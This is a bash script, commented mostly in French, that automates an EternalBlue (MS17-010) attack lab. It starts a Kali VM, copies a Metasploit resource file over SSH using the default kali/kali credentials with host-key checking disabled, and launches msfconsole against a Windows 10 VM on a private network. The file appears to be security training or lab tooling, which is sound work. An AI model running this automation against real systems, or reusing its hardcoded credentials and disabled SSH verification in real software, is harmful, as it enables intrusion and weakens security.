#!/bin/bash
# scripts/run_attack.sh
# Lance le scénario MS17-010 EternalBlue depuis Kali
# Utilisé comme subprocess par Flask pour automatiser l'exploitation
#
# Prérequis:
#   - Kali VM créée et opérationnelle
#   - SSH server actif sur Kali: sudo systemctl enable --now ssh
#   - Clé SSH configurée OU password auth activée
#   - Métasploit installé: sudo apt install metasploitframework
#   - RC file présent: ms17_010.rc
#
# Exécution:
#   Option 1 (Linux/WSL): ./run_attack.sh
#   Option 2 (Windows PowerShell): pwsh -Command "bash ./scripts/run_attack.sh"
#   Option 3 (Flask): subprocess.run(['bash', 'scripts/run_attack.sh'])

set -e  # Arrêter à la première erreur

# ============================================
# Configuration
# ============================================
KALI_VM="Kali"
RC_FILE_HOST="msf/ms17_010.rc"     # Chemin sur host Windows
RC_FILE_KALI="/root/ms17_010.rc"   # Chemin sur Kali
TARGET_IP="192.168.56.10"
ATTACKER_IP="192.168.56.20"
SSH_USER="kali"
SSH_PASS="kali"  # Default Kali password (change if modified)
TIMEOUT=300  # 5 minutes max
PROJECT_ROOT="$(cd "$(dirname "$0")/.." && pwd)"

echo "========================================"
echo "MS17-010 EternalBlue Automated Attack"
echo "========================================"
echo "[*] Start time: $(date)"
echo "[*] Target: $TARGET_IP"
echo "[*] Attacker: $ATTACKER_IP"
echo "[*] RC Script: $RC_FILE"
echo ""

# ============================================
# Étape 1: Vérifier que le script de ressource existe
# ============================================
echo "[*] Vérification du fichier RC..."

# Support both absolute and relative paths
if [ -f "$RC_FILE_HOST" ]; then
    RC_FILE_FULL="$(cd "$(dirname "$RC_FILE_HOST")" && pwd)/$(basename "$RC_FILE_HOST")"
    echo "[+] Fichier RC trouvé: $RC_FILE_FULL"
elif [ -f "$PROJECT_ROOT/$RC_FILE_HOST" ]; then
    RC_FILE_FULL="$PROJECT_ROOT/$RC_FILE_HOST"
    echo "[+] Fichier RC trouvé: $RC_FILE_FULL"
else
    echo "[ERROR] Fichier RC non trouvé: $RC_FILE_HOST"
    echo "[ERROR] Chemins vérifiés:"
    echo "  - $(pwd)/$RC_FILE_HOST"
    echo "  - $PROJECT_ROOT/$RC_FILE_HOST"
    exit 1
fi
echo ""

# ============================================
# Étape 2: Démarrer Kali si nécessaire (Windows/WSL uniquement)
# ============================================
echo "[*] Vérification de Kali..."

# Déterminer le système d'exploitation
if command -v VBoxManage &> /dev/null; then
    # VBoxManage disponible - on peut contrôler les VMs
    VBOXMANAGE_CMD="VBoxManage"
elif [ -f "/mnt/c/Program Files/Oracle/VirtualBox/VBoxManage.exe" ]; then
    VBOXMANAGE_CMD="/mnt/c/Program Files/Oracle/VirtualBox/VBoxManage.exe"
else
    echo "[!] AVERTISSEMENT: VBoxManage non accessible"
    echo "[!] Assurez-vous que Kali est en cours d'exécution"
    VBOXMANAGE_CMD=""
fi

if [ -n "$VBOXMANAGE_CMD" ]; then
    if $VBOXMANAGE_CMD showvminfo "$KALI_VM" --machinereadable 2>/dev/null | grep -q "VMState=\"running\""; then
        echo "[+] Kali est en cours d'exécution"
    else
        echo "[!] Démarrage de Kali en mode headless..."
        $VBOXMANAGE_CMD startvm "$KALI_VM" --type headless
        echo "[*] Attente du démarrage (20 secondes)..."
        sleep 20
    fi
else
    echo "[*] Vérification manuelle: Kali doit être en cours d'exécution"
fi
echo ""

# ============================================
# Étape 3: Vérifier la connectivité avec la cible
# ============================================
echo "[*] Test de connectivité avec la cible..."

if ping -c 1 -W 2 "$TARGET_IP" &> /dev/null; then
    echo "[+] Cible accessible"
else
    echo "[!] AVERTISSEMENT: La cible n'est pas accessible"
    echo "[!] Assurez-vous que la VM Windows10 est en cours d'exécution"
    # Continue quand même - Windows10 peut être en cours de démarrage
fi
echo ""

# ============================================
# Étape 4: Transférer le fichier RC via SCP
# ============================================
echo "[*] Transfert du fichier RC vers Kali..."

if scp -o StrictHostKeyChecking=no \
       -o UserKnownHostsFile=/dev/null \
       -o ConnectTimeout=5 \
       "$RC_FILE_FULL" \
       "${SSH_USER}@${ATTACKER_IP}:${RC_FILE_KALI}" 2>/dev/null; then
    echo "[+] Fichier RC transféré avec succès"
elif [ $? -eq 255 ]; then
    echo "[!] ERREUR SSH: Vérifiez que:"
    echo "    1. Kali est accessible (192.168.56.20)"
    echo "    2. SSH est actif: sudo systemctl enable --now ssh"
    echo "    3. Les identifiants sont corrects (par défaut: kali/kali)"
    exit 1
fi
echo ""

# ============================================
# Étape 5: Exécuter Metasploit via SSH
# ============================================
echo "[*] Lancement de Metasploit sur Kali..."
echo "[*] Commande: msfconsole -q -r $RC_FILE_KALI"
echo ""

# SSH vers Kali et exécuter Metasploit
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=10 \
    -o BatchMode=yes \
    "${SSH_USER}@${ATTACKER_IP}" \
    "timeout ${TIMEOUT} msfconsole -q -r ${RC_FILE_KALI} 2>&1 || true"

EXIT_CODE=$?

echo ""
echo "========================================"
echo "[*] Fin de l'attaque: $(date)"
echo "[*] Code de sortie: $EXIT_CODE"

if [ $EXIT_CODE -eq 0 ]; then
    echo "[+] SUCCÈS: Exploitation terminée ✓"
else
    echo "[-] ATTENTION: Code de sortie non-zéro ($EXIT_CODE)"
fi

echo "========================================"

exit $EXIT_CODE
